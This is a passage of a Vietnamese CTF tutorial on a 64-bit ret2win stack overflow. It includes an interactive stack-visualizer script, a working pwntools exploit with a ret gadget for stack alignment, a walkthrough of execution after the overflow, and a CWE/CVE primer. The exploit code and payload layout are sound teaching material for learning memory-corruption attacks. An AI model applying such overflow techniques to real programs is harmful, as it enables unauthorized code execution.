.sbo-demo {
  --sbo-blue: #2f7df6;
  --sbo-blue-soft: rgba(47, 125, 246, .13);
  --sbo-blue-line: rgba(47, 125, 246, .45);
  --sbo-orange: #d97706;
  --sbo-orange-soft: rgba(245, 158, 11, .16);
  --sbo-orange-line: rgba(245, 158, 11, .5);
  --sbo-red: #dc2626;
  --sbo-red-soft: rgba(220, 38, 38, .12);
  --sbo-red-line: rgba(220, 38, 38, .45);
  --sbo-green: #16a34a;
  --sbo-green-soft: rgba(34, 197, 94, .15);
  --sbo-green-line: rgba(34, 197, 94, .45);
  --sbo-purple: #7c3aed;
  --sbo-purple-soft: rgba(124, 58, 237, .13);
  --sbo-purple-line: rgba(124, 58, 237, .45);
  --sbo-muted: var(--text-muted-color, #777);
  --sbo-border: rgba(127, 127, 127, .28);
  --sbo-mono: ui-monospace, SFMono-Regular, Menlo, Consolas, "Liberation Mono", monospace;
  margin: 1.6rem 0 2rem;
  padding: .95rem 1rem 1rem;
  border: 1px solid var(--sbo-border);
  border-radius: 12px;
  background: var(--card-bg, #fff);
  color: var(--text-color, #222);
  box-shadow: 0 8px 24px rgba(15, 23, 42, .06);
}
html[data-mode='dark'] .sbo-demo {
  --sbo-blue: #62a4ff;
  --sbo-blue-soft: rgba(98, 164, 255, .16);
  --sbo-blue-line: rgba(98, 164, 255, .5);
  --sbo-orange: #fbbf24;
  --sbo-orange-soft: rgba(251, 191, 36, .14);
  --sbo-orange-line: rgba(251, 191, 36, .5);
  --sbo-red: #f87171;
  --sbo-red-soft: rgba(248, 113, 113, .14);
  --sbo-red-line: rgba(248, 113, 113, .5);
  --sbo-green: #4ade80;
  --sbo-green-soft: rgba(74, 222, 128, .14);
  --sbo-green-line: rgba(74, 222, 128, .45);
  --sbo-purple: #a78bfa;
  --sbo-purple-soft: rgba(167, 139, 250, .14);
  --sbo-purple-line: rgba(167, 139, 250, .45);
  box-shadow: 0 8px 24px rgba(0, 0, 0, .25);
}
@media (prefers-color-scheme: dark) {
  html:not([data-mode]) .sbo-demo {
    --sbo-blue: #62a4ff;
    --sbo-blue-soft: rgba(98, 164, 255, .16);
    --sbo-blue-line: rgba(98, 164, 255, .5);
    --sbo-orange: #fbbf24;
    --sbo-orange-soft: rgba(251, 191, 36, .14);
    --sbo-orange-line: rgba(251, 191, 36, .5);
    --sbo-red: #f87171;
    --sbo-red-soft: rgba(248, 113, 113, .14);
    --sbo-red-line: rgba(248, 113, 113, .5);
    --sbo-green: #4ade80;
    --sbo-green-soft: rgba(74, 222, 128, .14);
    --sbo-green-line: rgba(74, 222, 128, .45);
    --sbo-purple: #a78bfa;
    --sbo-purple-soft: rgba(167, 139, 250, .14);
    --sbo-purple-line: rgba(167, 139, 250, .45);
    box-shadow: 0 8px 24px rgba(0, 0, 0, .25);
  }
}
.sbo-head {
  font-weight: 700;
  font-size: .98rem;
  margin-bottom: .35rem;
  display: flex;
  align-items: center;
  gap: .5rem;
}
.sbo-head::before {
  content: '';
  width: .55rem;
  height: .55rem;
  border-radius: 2px;
  background: var(--sbo-blue);
}
.sbo-desc {
  font-size: .86rem;
  color: var(--sbo-muted);
  margin: 0 0 .8rem;
}
.sbo-toolbar {
  display: flex;
  flex-direction: column;
  gap: .55rem;
  margin-bottom: .55rem;
}
.sbo-modes {
  display: flex;
  flex-wrap: wrap;
  gap: .9rem;
  font-size: .82rem;
  font-weight: 600;
}
.sbo-modes label {
  display: inline-flex;
  align-items: center;
  gap: .3rem;
  cursor: pointer;
}
.sbo-check {
  color: var(--sbo-orange);
}
.sbo-presets {
  display: flex;
  flex-wrap: wrap;
  gap: .35rem;
}
.sbo-btn {
  font-family: var(--sbo-mono);
  font-size: .74rem;
  font-weight: 600;
  padding: .3rem .55rem;
  border-radius: 7px;
  border: 1px solid var(--sbo-border);
  background: transparent;
  color: var(--text-color, #222);
  cursor: pointer;
}
.sbo-btn:hover {
  border-color: var(--sbo-blue);
  color: var(--sbo-blue);
}
.sbo-btn.primary {
  border-color: var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
  color: var(--sbo-blue);
}
.sbo-input {
  width: 100%;
  box-sizing: border-box;
  font-family: var(--sbo-mono);
  font-size: .78rem;
  line-height: 1.45;
  padding: .5rem .6rem;
  border-radius: 9px;
  border: 1px solid var(--sbo-border);
  background: rgba(127, 127, 127, .06);
  color: var(--text-color, #222);
  resize: vertical;
  word-break: break-all;
}
.sbo-input:focus {
  outline: 2px solid var(--sbo-blue-line);
  border-color: var(--sbo-blue);
}
.sbo-err {
  color: var(--sbo-red);
  font-size: .78rem;
  min-height: 1.1rem;
  margin-top: .25rem;
}
.sbo-layout {
  display: grid;
  grid-template-columns: minmax(0, 1.15fr) minmax(0, .85fr);
  gap: 1rem;
  margin-top: .7rem;
}
.sbo-stack {
  border: 1px solid var(--sbo-border);
  border-radius: 10px;
  padding: .65rem .7rem;
  background: rgba(127, 127, 127, .035);
}
.sbo-dir {
  font-family: var(--sbo-mono);
  font-size: .68rem;
  color: var(--sbo-muted);
  text-align: center;
  letter-spacing: .02em;
}
.sbo-dir.top {
  margin-bottom: .35rem;
}
.sbo-dir.bottom {
  margin-top: .35rem;
}
.sbo-row {
  border-radius: 8px;
  border: 1px solid var(--sbo-border);
  padding: .35rem .45rem;
  margin-bottom: .35rem;
}
.sbo-row.good {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
}
.sbo-row.warn {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
}
.sbo-row.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
}
.sbo-row-head {
  display: flex;
  justify-content: space-between;
  gap: .5rem;
  font-family: var(--sbo-mono);
  font-size: .68rem;
  color: var(--sbo-muted);
  margin-bottom: .25rem;
}
.sbo-row-name {
  font-weight: 700;
  color: var(--text-color, #222);
}
.sbo-row-body {
  display: flex;
  align-items: center;
  flex-wrap: wrap;
  gap: .45rem;
}
.sbo-bytes {
  display: inline-flex;
  gap: .18rem;
}
.sbo-byte {
  width: 23px;
  height: 22px;
  display: inline-flex;
  align-items: center;
  justify-content: center;
  font-family: var(--sbo-mono);
  font-size: .66rem;
  font-weight: 700;
  border-radius: 5px;
  border: 1px solid transparent;
}
.sbo-byte.empty {
  border: 1px dashed var(--sbo-border);
  color: var(--sbo-muted);
  font-weight: 400;
}
.sbo-byte.rbp {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
  color: var(--sbo-orange);
}
.sbo-byte.rip {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
  color: var(--sbo-red);
}
.sbo-byte.canary {
  border-color: var(--sbo-purple-line);
  background: var(--sbo-purple-soft);
  color: var(--sbo-purple);
}
.sbo-byte.canary.ok {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
  color: var(--sbo-green);
}
.sbo-byte.canary.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
  color: var(--sbo-red);
}
.sbo-row-val {
  font-family: var(--sbo-mono);
  font-size: .7rem;
  color: var(--sbo-muted);
  overflow-wrap: anywhere;
}
.sbo-mono {
  font-family: var(--sbo-mono);
}
.sbo-buffer {
  border: 1px solid var(--sbo-blue-line);
  border-radius: 8px;
  padding: .4rem .45rem .3rem;
  background: var(--sbo-blue-soft);
}
.sbo-buffer-head {
  font-family: var(--sbo-mono);
  font-size: .68rem;
  font-weight: 700;
  color: var(--sbo-blue);
  margin-bottom: .3rem;
}
.sbo-cells {
  display: grid;
  grid-template-columns: repeat(16, minmax(0, 1fr));
  gap: .16rem;
}
.sbo-bcell {
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  gap: .05rem;
  min-height: 30px;
  border-radius: 4px;
  border: 1px solid var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
  font-family: var(--sbo-mono);
  line-height: 1;
}
.sbo-bcell .idx {
  font-size: .5rem;
  color: var(--sbo-muted);
}
.sbo-bcell .hex {
  font-size: .64rem;
  font-weight: 700;
  color: var(--sbo-blue);
}
.sbo-bcell.empty {
  border-style: dashed;
  background: transparent;
  opacity: .55;
}
.sbo-bcell.empty .hex {
  color: var(--sbo-muted);
  font-weight: 400;
}
.sbo-buffer-foot {
  display: flex;
  justify-content: space-between;
  font-family: var(--sbo-mono);
  font-size: .62rem;
  color: var(--sbo-muted);
  margin-top: .2rem;
}
.sbo-side {
  display: flex;
  flex-direction: column;
  gap: .65rem;
  min-width: 0;
}
.sbo-stats {
  border: 1px solid var(--sbo-border);
  border-radius: 10px;
  padding: .6rem .7rem;
  font-family: var(--sbo-mono);
  font-size: .74rem;
  line-height: 1.7;
  overflow-wrap: anywhere;
}
.sbo-stats code {
  font-family: var(--sbo-mono);
  color: var(--sbo-blue);
}
.sbo-verdict {
  border-radius: 10px;
  border: 1px solid var(--sbo-border);
  padding: .65rem .7rem;
  font-size: .8rem;
  line-height: 1.55;
  overflow-wrap: anywhere;
}
.sbo-verdict-title {
  font-weight: 700;
  margin-bottom: .25rem;
}
.sbo-verdict.info {
  border-color: var(--sbo-blue-line);
  background: var(--sbo-blue-soft);
}
.sbo-verdict.good {
  border-color: var(--sbo-green-line);
  background: var(--sbo-green-soft);
}
.sbo-verdict.good .sbo-verdict-title {
  color: var(--sbo-green);
}
.sbo-verdict.warn {
  border-color: var(--sbo-orange-line);
  background: var(--sbo-orange-soft);
}
.sbo-verdict.warn .sbo-verdict-title {
  color: var(--sbo-orange);
}
.sbo-verdict.bad {
  border-color: var(--sbo-red-line);
  background: var(--sbo-red-soft);
}
.sbo-verdict.bad .sbo-verdict-title {
  color: var(--sbo-red);
}
.sbo-verdict-body {
  color: var(--text-color, #222);
}
@media (max-width: 767px) {
  .sbo-layout {
    grid-template-columns: 1fr;
  }
  .sbo-cells {
    grid-template-columns: repeat(8, minmax(0, 1fr));
  }
  .sbo-byte {
    width: 21px;
  }
}
@media (max-width: 420px) {
  .sbo-demo {
    padding: .8rem .7rem .85rem;
  }
  .sbo-byte {
    width: 19px;
    font-size: .6rem;
  }
}
</style>

<script>
(function () {
  var root = document.getElementById('sbo-demo');
  if (!root) return;

  var WIN_HEX = '0x00000000004011b9';
  var RET_HEX = '0x000000000040101a';
  var WIN_BYTES = [0xb9, 0x11, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00];
  var RET_BYTES = [0x1a, 0x10, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00];
  var CANARY = [0x00, 0x5a, 0x3c, 0x91, 0xe7, 0x42, 0x8b, 0xd1];

  var input = document.getElementById('sbo-input');
  var errEl = document.getElementById('sbo-err');
  var canaryChk = document.getElementById('sbo-canary');
  var modeInputs = root.querySelectorAll('input[name="sbo-mode"]');
  var cellsEl = document.getElementById('sbo-cells');
  var bufferHead = document.getElementById('sbo-buffer-head');
  var rowRip = document.getElementById('sbo-row-rip');
  var rowRbp = document.getElementById('sbo-row-rbp');
  var rowCanary = document.getElementById('sbo-row-canary');
  var statsEl = document.getElementById('sbo-stats');
  var verdictEl = document.getElementById('sbo-verdict');

  var bytes = [];
  var mode = 'hex';

  function hx(n) {
    return (n < 16 ? '0' : '') + n.toString(16);
  }

  function bytesToHex(arr) {
    var out = [];
    for (var i = 0; i < arr.length; ++i) out.push(hx(arr[i]));
    return out.join(' ');
  }

  function bytesToAscii(arr) {
    var s = '';
    for (var i = 0; i < arr.length; ++i) {
      s += (arr[i] >= 32 && arr[i] <= 126) ? String.fromCharCode(arr[i]) : '.';
    }
    return s;
  }

  function parseHex(str) {
    var clean = str.replace(/0x/gi, '').replace(/[^0-9a-fA-F]/g, '');
    if (clean.length % 2 !== 0) return { error: 'Chuỗi hex có số ký tự lẻ.' };
    var out = [];
    for (var i = 0; i < clean.length; i += 2) out.push(parseInt(clean.substr(i, 2), 16));
    return { bytes: out };
  }

  function parseAscii(str) {
    var out = [];
    for (var i = 0; i < str.length; ++i) out.push(str.charCodeAt(i) & 0xff);
    return { bytes: out };
  }

  function presetBytes(name) {
    var out = [], i;
    function fill(n, v) { for (var k = 0; k < n; ++k) out.push(v); }
    if (name === 'a32') {
      fill(32, 0x41);
    } else if (name === 'a72') {
      fill(72, 0x41);
    } else if (name === 'a80') {
      fill(80, 0x41);
    } else if (name === 'win') {
      fill(64, 0x41);
      fill(8, 0x42);
      for (i = 0; i < 8; ++i) out.push(RET_BYTES[i]);
      for (i = 0; i < 8; ++i) out.push(WIN_BYTES[i]);
    } else if (name === 'noret') {
      fill(64, 0x41);
      fill(8, 0x42);
      for (i = 0; i < 8; ++i) out.push(WIN_BYTES[i]);
    }
    return out;
  }

  function readSlot(arr, start) {
    var b = [], count = 0, i;
    for (i = 0; i < 8; ++i) {
      var p = start + i;
      b.push(p < arr.length ? arr[p] : null);
    }
    var hex = '0x';
    for (i = 7; i >= 0; --i) {
      if (b[i] === null) {
        hex += '??';
      } else {
        hex += hx(b[i]);
        ++count;
      }
    }
    return { bytes: b, count: count, hex: hex, full: count === 8 };
  }

  function bytesHtml(slot, cls, baseOffset, compare) {
    var h = '';
    for (var i = 0; i < 8; ++i) {
      var b = slot.bytes[i];
      var c = 'sbo-byte ' + cls;
      if (b === null) {
        c += ' empty';
      } else if (compare) {
        c += (b === compare[i]) ? ' ok' : ' bad';
      }
      h += '<span class="' + c + '" title="offset ' + (baseOffset + i) + '">' +
           (b === null ? '··' : hx(b)) + '</span>';
    }
    return h;
  }

  function renderRow(el, title, addr, slot, baseOffset, cls, valueHtml) {
    el.innerHTML =
      '<div class="sbo-row-head">' +
        '<span class="sbo-row-name">' + title + '</span>' +
        '<span class="sbo-row-addr">' + addr + '</span>' +
      '</div>' +
      '<div class="sbo-row-body">' +
        '<div class="sbo-bytes">' + bytesHtml(slot, cls, baseOffset, null) + '</div>' +
        '<div class="sbo-row-val">' + valueHtml + '</div>' +
      '</div>';
  }

  function renderCanaryRow(start) {
    var slot = readSlot(bytes, start);
    var h = '';
    for (var i = 0; i < 8; ++i) {
      var b = slot.bytes[i];
      var c = 'sbo-byte canary';
      if (b === null) c += ' empty';
      else c += (b === CANARY[i]) ? ' ok' : ' bad';
      h += '<span class="' + c + '" title="offset ' + (start + i) +
           ' · canary gốc 0x' + hx(CANARY[i]) + '">' +
           (b === null ? '··' : hx(b)) + '</span>';
    }
    rowCanary.innerHTML =
      '<div class="sbo-row-head">' +
        '<span class="sbo-row-name">stack canary</span>' +
        '<span class="sbo-row-addr">[rbp - 0x08] · offset ' + start + '..' + (start + 7) + '</span>' +
      '</div>' +
      '<div class="sbo-row-body">' +
        '<div class="sbo-bytes">' + h + '</div>' +
        '<div class="sbo-row-val">mẫu: <span class="sbo-mono">00 5a 3c 91 e7 42 8b d1</span></div>' +
      '</div>';
  }

  function renderBuffer() {
    var h = '';
    for (var i = 0; i < 64; ++i) {
      var b = i < bytes.length ? bytes[i] : null;
      h += '<span class="sbo-bcell' + (b === null ? ' empty' : '') + '" title="name[' + i +
           '] · offset ' + i + '"><span class="idx">' + i + '</span>' +
           '<span class="hex">' + (b === null ? '··' : hx(b)) + '</span></span>';
    }
    cellsEl.innerHTML = h;
  }

  function render() {
    var canaryOn = canaryChk.checked;
    var layout = canaryOn
      ? { canary: 64, rbp: 72, rip: 80, bufLabel: 'name[64] · bắt đầu ở rbp - 0x48' }
      : { canary: -1, rbp: 64, rip: 72, bufLabel: 'name[64] · bắt đầu ở rbp - 0x40' };

    bufferHead.textContent = layout.bufLabel;
    renderBuffer();

    var rbpSlot = readSlot(bytes, layout.rbp);
    var ripSlot = readSlot(bytes, layout.rip);
    var rbpLabel = layout.rbp === 64 ? '[rbp + 0x00] · offset 64..71' : '[rbp + 0x00] · offset 72..79';
    var ripLabel = layout.rip === 72 ? '[rbp + 0x08] · offset 72..79' : '[rbp + 0x08] · offset 80..87';

    rowRip.classList.remove('good', 'warn', 'bad');
    rowRbp.classList.remove('good', 'warn', 'bad');
    rowCanary.classList.toggle('sbo-hidden', !canaryOn);
    rowCanary.style.display = canaryOn ? '' : 'none';

    if (canaryOn) {
      renderCanaryRow(layout.canary);
    }

    renderRow(rowRbp, 'saved RBP', rbpLabel, rbpSlot, layout.rbp, 'rbp',
      rbpSlot.count === 0 ? 'chưa bị ghi đè' : '= <span class="sbo-mono">' + rbpSlot.hex + '</span>');
    renderRow(rowRip, 'saved RIP', ripLabel, ripSlot, layout.rip, 'rip',
      ripSlot.count === 0 ? 'return address gốc' : '= <span class="sbo-mono">' + ripSlot.hex + '</span>');

    var canaryOk = true;
    if (canaryOn) {
      for (var i = 0; i < 8; ++i) {
        var cb = readSlot(bytes, layout.canary).bytes[i];
        if (cb !== null && cb !== CANARY[i]) canaryOk = false;
      }
    }

    var verdict = { kind: 'info', title: '', body: '' };
    var ripFull = ripSlot.full;
    var winMatches = ripFull && ripSlot.hex === WIN_HEX;
    var retMatches = ripFull && ripSlot.hex === RET_HEX;
    var nextSlot = readSlot(bytes, layout.rip + 8);

    if (bytes.length <= 64) {
      verdict.kind = 'info';
      verdict.title = 'Chưa tràn ra khỏi name[64]';
      verdict.body = 'Payload mới dài ' + bytes.length + ' byte, chưa chạm tới saved RBP (offset ' +
        layout.rbp + ') hay saved RIP (offset ' + layout.rip + '). Chương trình chạy bình thường.';
    } else if (canaryOn && !canaryOk) {
      verdict.kind = 'bad';
      verdict.title = '*** stack smashing detected ***';
      verdict.body = 'Payload đã ghi đè stack canary ở offset 64..71. Trước khi return, hàm kiểm tra ' +
        'canary với fs:0x28 và gọi __stack_chk_fail() → abort (SIGABRT). RIP không bị dùng. Muốn đi tiếp ' +
        'phải leak hoặc giữ nguyên 8 byte canary.';
      rowCanary.classList.add('bad');
    } else if (ripSlot.count === 0) {
      verdict.kind = 'warn';
      verdict.title = 'Đã đè saved RBP nhưng chưa chạm saved RIP';
      verdict.body = 'Payload dài ' + bytes.length + ' byte, dừng trước offset ' + layout.rip +
        '. Saved RBP bị đổi thành ' + rbpSlot.hex + ' nhưng return address vẫn nguyên. Chưa kiểm soát được ' +
        'RIP; khi main trả về libc có thể dùng RBP đã hỏng và crash, nhưng không phải do điều khiển RIP.';
      rowRbp.classList.add('warn');
    } else if (!ripFull) {
      verdict.kind = 'warn';
      verdict.title = 'Ghi đè một phần saved RIP';
      verdict.body = 'Mới có ' + ripSlot.count + '/8 byte của saved RIP bị thay, các byte còn lại vẫn là ' +
        'địa chỉ gốc. Giá trị hiện tại: ' + ripSlot.hex + '. Partial overwrite có thể dùng để nhảy lệch ' +
        'trong cùng vùng code, nhưng ở đây thường chỉ crash.';
      rowRip.classList.add('warn');
    } else if (winMatches) {
      verdict.kind = 'warn';
      verdict.title = 'RIP = win() nhưng sai stack alignment';
      verdict.body = 'saved RIP = 0x4011b9. main ret thẳng vào win() làm RSP % 16 = 0 tại entry của win, ' +
        'trong khi ABI cần RSP % 16 = 8. system() bên trong thường crash ở movaps. Thêm một ret gadget ' +
        '(0x40101a) trước win() để lệch RSP thêm 8 byte.';
      rowRip.classList.add('warn');
    } else if (retMatches) {
      if (nextSlot.full && nextSlot.hex === WIN_HEX) {
        verdict.kind = 'good';
        verdict.title = 'ret gadget → win(): đúng alignment';
        verdict.body = 'main ret → ret gadget 0x40101a → win 0x4011b9. Tại entry của win, RSP % 16 = 8 đúng ABI, ' +
          'system("cat /flag.txt") chạy rồi exit(0) thoát sạch. Đây là payload hoàn chỉnh.';
        rowRip.classList.add('good');
      } else if (nextSlot.full) {
        verdict.kind = 'bad';
        verdict.title = 'ret gadget → địa chỉ không phải win()';
        verdict.body = 'ret gadget tiêu thêm 8 byte rồi nhảy tới ' + nextSlot.hex + '. Địa chỉ này không phải ' +
          'win() (0x4011b9) nên sẽ SIGSEGV.';
        rowRip.classList.add('bad');
      } else {
        verdict.kind = 'warn';
        verdict.title = 'RIP = ret gadget nhưng thiếu địa chỉ kế tiếp';
        verdict.body = 'Sau ret gadget cần thêm 8 byte p64(win) = b9 11 40 00 00 00 00 00 ở offset ' +
          (layout.rip + 8) + '.';
        rowRip.classList.add('warn');
      }
    } else {
      verdict.kind = 'bad';
      verdict.title = ripSlot.hex === '0x4141414141414141'
        ? 'SIGSEGV với RIP = 0x4141414141414141'
        : 'SIGSEGV với RIP = ' + ripSlot.hex;
      verdict.body = 'ret nạp saved RIP thành ' + ripSlot.hex + ' và nhảy tới địa chỉ không hợp lệ. ' +
        'Offset tới saved RIP là ' + layout.rip + '.';
      rowRip.classList.add('bad');
    }

    var stats = [];
    stats.push('<div><strong>' + bytes.length + '</strong> byte payload</div>');
    stats.push('<div>offset saved RIP: <strong>' + layout.rip + '</strong> (0x' + hx(layout.rip) + ')</div>');
    stats.push('<div>saved RBP: <code>' + (rbpSlot.count === 0 ? 'chưa đổi' : rbpSlot.hex) + '</code></div>');
    stats.push('<div>saved RIP: <code>' + (ripSlot.count === 0 ? 'chưa đổi' : ripSlot.hex) + '</code></div>');
    if (canaryOn) {
      stats.push('<div>canary: <code>' + (canaryOk ? 'còn nguyên' : 'ĐÃ BỊ SỬA') + '</code></div>');
    }
    if (bytes.length > layout.rip + 8) {
      stats.push('<div>byte nằm sau saved RIP (vùng caller stack / chỗ cho ret gadget): <strong>' +
        (bytes.length - layout.rip - 8) + '</strong> byte</div>');
    }
    statsEl.innerHTML = stats.join('');

    verdictEl.className = 'sbo-verdict ' + verdict.kind;
    verdictEl.innerHTML = '<div class="sbo-verdict-title">' + verdict.title + '</div>' +
      '<div class="sbo-verdict-body">' + verdict.body + '</div>';
  }

  function handleInput() {
    var res = mode === 'hex' ? parseHex(input.value) : parseAscii(input.value);
    if (res.error) {
      errEl.textContent = res.error;
      return;
    }
    errEl.textContent = '';
    bytes = res.bytes;
    render();
  }

  function setMode(nextMode) {
    if (mode === nextMode) return;
    mode = nextMode;
    for (var i = 0; i < modeInputs.length; ++i) {
      modeInputs[i].checked = (modeInputs[i].value === mode);
    }
    input.value = mode === 'hex' ? bytesToHex(bytes) : bytesToAscii(bytes);
    if (mode === 'ascii') bytes = parseAscii(input.value).bytes;
    errEl.textContent = '';
    render();
  }

  for (var m = 0; m < modeInputs.length; ++m) {
    modeInputs[m].addEventListener('change', function () {
      setMode(this.value);
    });
  }

  input.addEventListener('input', handleInput);
  canaryChk.addEventListener('change', render);

  var presetBtns = root.querySelectorAll('[data-preset]');
  for (var p = 0; p < presetBtns.length; ++p) {
    presetBtns[p].addEventListener('click', function () {
      var name = this.getAttribute('data-preset');
      var b = presetBytes(name);
      mode = 'hex';
      for (var j = 0; j < modeInputs.length; ++j) {
        modeInputs[j].checked = (modeInputs[j].value === 'hex');
      }
      input.value = bytesToHex(b);
      errEl.textContent = '';
      bytes = b;
      render();
    });
  }

  document.getElementById('sbo-clear').addEventListener('click', function () {
    input.value = '';
    errEl.textContent = '';
    bytes = [];
    render();
  });

  // Trạng thái ban đầu: 80 byte 'A' để thấy saved RIP bị đè bởi 0x41...
  bytes = presetBytes('a80');
  input.value = bytesToHex(bytes);
  render();
})();
</script>

## Exploit với pwntools

### Payload gồm những gì?

Đã biết offset saved RIP là 72, địa chỉ `win` là `0x4011b9` (do no PIE), giờ ghép payload và gửi đi.

```python
from pwn import *

elf = ELF("./chall")
context.binary = elf

win = elf.symbols["win"]                      # 0x4011b9
ret = ROP(elf).find_gadget(["ret"]).address   # 0x40101a

io = process("./chall")                       # remote: io = remote("host", 1337)
io.recvuntil(b"Ten cua ban: ")

payload  = b"A" * 64      # lấp đầy name[64]
payload += b"B" * 8       # đè saved RBP
payload += p64(ret)       # ret gadget để căn stack
payload += p64(win)       # đè saved RIP → win()

io.sendline(payload)
io.interactive()
```

| Thành phần | Offset | Độ dài | Giá trị | Ý nghĩa |
| --- | --- | --- | --- | --- |
| `b"A" * 64` | 0..63 | 64 | `0x41` lặp lại | Lấp đầy `name[64]` |
| `b"B" * 8` | 64..71 | 8 | `0x42` lặp lại | Đè saved RBP; giá trị tùy ý vì `leave` chỉ pop nó vào RBP, còn địa chỉ RSP đã tính từ RBP trước khi pop |
| `p64(ret)` | 72..79 | 8 | `0x40101a` | Gadget `ret`, tiêu thêm 8 byte để căn RSP |
| `p64(win)` | 80..87 | 8 | `0x4011b9` | Địa chỉ `win()`, được gadget `ret` nhảy tới |

Payload sau khi `p64` có dạng byte:

```text
offset 0x00: 41 41 ... (64 byte 'A')
offset 0x40: 42 42 42 42 42 42 42 42
offset 0x48: 1a 10 40 00 00 00 00 00   # 0x000000000040101a (ret)
offset 0x50: b9 11 40 00 00 00 00 00   # 0x00000000004011b9 (win)
```

`p64(x)` của pwntools đóng gói số 64-bit theo little-endian, nên `p64(0x4011b9)` cho ra đúng 8 byte `b9 11 40 00 00 00 00 00`. Payload dài 88 byte, nhỏ hơn 256 nên `read(0, name, 256)` đọc dư sức. Dùng `sendline` sẽ thêm một byte `\n` ở offset 88, rơi vào stack của hàm gọi phía trên saved RIP nên không ảnh hưởng gì.

### Luồng thực thi sau khi tràn

1. `read(0, name, 256)` copy 88 byte từ stdin vào stack bắt đầu từ `rbp - 0x40`.
2. `printf` in lời chào; vì payload chứa các byte `0x00` trong `p64(ret)` nên `%s` dừng ở đó, không in lỗi gì đáng kể.
3. `main` chạy `leave`: `mov rsp, rbp; pop rbp`. RSP trỏ vào saved RIP (`rbp + 8`), saved RBP bị pop thành `0x4242424242424242`.
4. `ret` lấy 8 byte tại offset 72 nạp vào RIP: RIP = `0x40101a` (gadget `ret`), RSP tăng thêm 8.
5. Gadget `ret` lấy tiếp 8 byte tại offset 80 nạp vào RIP: RIP = `0x4011b9` (`win`), RSP tăng thêm 8.
6. `win()` chạy `system("cat /flag.txt")`, in flag, rồi `exit(0)`.

### Vì sao phải thêm một `ret` gadget?

Như đã nhắc ở phần stack alignment: ABI yêu cầu lúc vào hàm `RSP % 16 == 8`. Nếu bỏ `p64(ret)` mà để saved RIP = `win` luôn, chương trình vẫn điều khiển được RIP nhưng thường chết trong `system()` với `SIGSEGV` ở một lệnh `movaps`.

Bảng theo dõi RSP trong `main`:

| Thời điểm | RSP mod 16 |
| --- | --- |
| Vào `main` (ngay sau `call`) | 8 |
| Sau `push rbp` | 0 |
| Sau `sub rsp, 0x40` | 0 |
| Sau `leave` (`pop rbp`) | 8 |
| Sau `ret` nếu nhảy thẳng vào `win` | 0 → sai, ABI cần 8 tại entry của hàm |
| `ret` → gadget `ret` → `win` | 8 → đúng |

Ở bước 3, sau khi `pop rbp`, RSP trỏ vào saved RIP và đang có `RSP % 16 == 8`; lệnh `ret` của `main` pop saved RIP nên RSP trở thành `0 mod 16`. Nhảy thẳng vào `win` nghĩa là `win` bắt đầu với RSP sai alignment; bên trong `win`, `system()` dùng lệnh SSE (`movaps`) đòi hỏi địa chỉ 16-byte aligned nên crash.

Thêm một gadget `ret` (chỉ gồm instruction `ret`, trong bài ở `0x40101a`) vào giữa sẽ tốn thêm 8 byte trên stack, đưa `RSP % 16` về 8 khi vào `win`. Đây là lý do các write-up ret2win 64-bit hay có dòng `payload += p64(ret)` trước `p64(win)`.

Có thể tìm gadget `ret` bằng `ROPgadget` hoặc pwntools:

```python
ret = ROP(elf).find_gadget(["ret"]).address
# hoặc: ROPgadget --binary chall | grep " : ret$"
```

### Chạy thử

Ở local chưa có `/flag.txt` nên khi chạy sẽ thấy:

```text
$ python3 solve.py
[+] Starting local process './chall': pid 1234
Ten cua ban: Xin chao, AAAAAAAA...BBBBBBBB\x1a\x10@!
cat: /flag.txt: No such file or directory
[*] Process './chall' stopped with exit code 0
```

Thấy dòng `cat: /flag.txt: No such file or directory` là `win()` đã chạy; trên remote có file flag thì dòng đó là nội dung flag. Nếu bỏ `p64(ret)` để thử, chương trình sẽ chết với `SIGSEGV` ngay khi vào `system()`.

Khi gửi remote, đổi `process("./chall")` thành:

```python
io = remote("chall.example.com", 1337)
```

Chạy local trước để chắc offset và payload đúng, sau đó mới bắn remote.

### Dùng `flat` cho gọn

pwntools có hàm `flat` tự động điền khoảng trống giữa các offset:

```python
payload = flat({72: [ret, win]})
```

`flat` sẽ lấp 72 byte đầu bằng pattern cyclic rồi ghi `ret` tại offset 72 và `win` tại offset 80. Cách viết thủ công `b"A"*64 + b"B"*8 + p64(ret) + p64(win)` dễ đọc hơn khi mới làm quen; `flat` tiện khi cần ghi nhiều mốc offset khác nhau.

## Kiến thức thêm: CWE và CVE

Sau khi đã hiểu cơ chế, hai khái niệm hay gặp trong advisory/CTF write-up:

- **CWE (Common Weakness Enumeration)** là danh mục phân loại **kiểu điểm yếu/lỗi** trong phần mềm. Ví dụ CWE-121 mô tả *lớp lỗi* stack-based buffer overflow nói chung, áp dụng cho mọi chương trình mắc lỗi này.
- **CVE (Common Vulnerabilities and Exposures)** là mã định danh cho **một lỗ hổng cụ thể** trong một sản phẩm/phiên bản cụ thể, dạng `CVE-YYYY-NNNN`. Một CVE thường được gắn với một hoặc vài CWE và có điểm đánh giá mức độ nghiêm trọng (thường là CVSS).
- Nói ngắn gọn: **CWE là loại lỗi, CVE là một trường hợp lỗi cụ thể**. Một advisory có thể ghi kiểu: "CVE-2025-12345: stack-based buffer overflow in FooParser 1.2 (CWE-121) cho phép ghi ngoài biên và thực thi mã". Ở đây CVE-2025-12345 là bản ghi cụ thể, còn CWE-121 là phân loại kiểu lỗi.

Các CWE cùng họ hay đi kèm nhau:

| CWE | Tên | Đặc điểm nhận dạng |
| --- | --- | --- |
| CWE-121 | Stack-based Buffer Overflow | Ghi tràn biến cục bộ trên stack, đè saved RBP/canary/saved RIP (bài này) |
| CWE-122 | Heap-based Buffer Overflow | Ghi tràn vùng nhớ cấp phát bằng `malloc`/`new` trên heap |
| CWE-120 | Buffer Copy without Checking Size of Input | Copy không kiểm tra kích thước, thường là nguyên nhân gốc của CWE-121/122 |
